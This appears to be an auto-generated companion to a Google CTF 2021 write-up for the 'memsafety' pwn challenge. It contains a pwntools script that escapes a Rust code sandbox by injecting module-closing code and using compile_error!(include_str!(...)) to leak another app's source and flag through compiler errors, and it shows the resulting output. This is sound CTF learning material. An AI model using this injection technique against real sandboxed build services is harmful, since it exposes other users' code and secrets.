# Memsafety challenge

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-E828D42CE78A4986`
> Repository: justcatthefish/ctf-writeups
> Original path: 2021-06-18-GoogleCTF2021/pwn_memsafety/README.md
> Source: https://github.com/justcatthefish/ctf-writeups/blob/a4f88dd9865412f41b1981fa88e5893db01e20cc/2021-06-18-GoogleCTF2021/pwn_memsafety/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `general`
**Platform:** 2021 06 18 GoogleCTF 2021
**Difficulty:** 

## Description

Task description: The attachment aka the "public" part that the CTF participants got can be seen here: https://github.com/google/google-ctf/tree/master/2021/quals/pwn-memsafety/attachments For intended solution and task sources see https://github.com/google/google-ctf/tree/master/2021/quals/pwn-memsafety

## Concept

Task description: The attachment aka the "public" part that the CTF participants got can be seen here: https://github.com/google/google-ctf/tree/master/2021/quals/pwn-memsafety/attachments For intended solution and task sources see https://github.com/google/google-ctf/tree/master/2021/quals/pwn-memsafety

## Objective

Reproduce the documented solution for Memsafety challenge and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2
- Documented command 3

## Tools

python, pwntools, file

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

Documented artifact:
Provide a snippet of Rust code to run as an app in our edge compute.
We created a sandbox that doesn't allow any unsafe code and limits
what can be run, so we can be sure the different apps are well
isolated.

⇥Attachment
memsafety.2021.ctfcompetition.com 1337

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

```python
from pwn import *

code = '''
    pub struct State();
    
    impl State {
        pub fn new() -> prelude::Box {
            prelude::Box::new(State())
        }
    }

    impl prelude::Service for State {
        fn handle(&mut self, s: &str) {
            use prelude::*;
            prelude::log!("str={}", s);
        }
    }
}

pub mod bypass{
    pub fn foo() {
        compile_error!(include_str!("../../user-1/src/lib.rs"));
        // prelude::log!("LOL");
    }
'''
code += 'EOF'

if args.REMOTE:
    io = remote(args.HOST or 'memsafety.2021.ctfcompetition.com', args.PORT or 1337)
else:
    io = process('./chal.py')

io.recvuntil('===== Enter partial source for edge compute app (EOF to finish):\n')

io.sendline(code)

#io.shutdown('send')

print(io.recvall().decode())
```

### exploitation: Documented command 3

Run the documented command 3 and inspect its output.

**Expected:** (pwn) dc@ubuntu:~/gctf/pwn_memsafety$ python s.py 
[+] Starting local process './chal.py': pid 21043
[+] Receiving all data: Done (2.31KB)
[*] Process './chal.py' stopped with exit code 1 (pid 21043)
===== Input accepted!
===== Writing source to disk...
===== Building edge compute app...
   Compiling user-0 v0.1.0 (/home/dc/gctf/pwn_memsafety/sources/user-0)
error: /*
    Copyright 2021 Google LLC

    Licensed under the Apache License, Version 2.0 (the "License");
    you may not use this file except in compliance with the License.
    You may obtain a copy of the License at

        https://www.apache.org/licenses/LICENSE-2.0

    Unless required by applicable law or agreed to in writing, software
    distributed under the License is distributed on an "AS IS" BASIS,
    WITHOUT WARRANTIES OR CONDITIONS OF ANY KIND, either express or implied.
    See the License for the specific language governing permissions and
    limitations under the License.
*/
#![no_std]
use proc_sandbox::sandbox;

#[sandbox]
pub mod user {
    static FLAG: &'static str = "<REDACTED_FLAG>";
    use prelude::{mem::ManuallyDrop, Service, Box, String};
    pub struct State(ManuallyDrop);
    impl State

## Source

- Repository: `justcatthefish/ctf-writeups`
- Path: `2021-06-18-GoogleCTF2021/pwn_memsafety/README.md`
- Commit: `a4f88dd9865412f41b1981fa88e5893db01e20cc`
- URL: https://github.com/justcatthefish/ctf-writeups/blob/a4f88dd9865412f41b1981fa88e5893db01e20cc/2021-06-18-GoogleCTF2021/pwn_memsafety/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
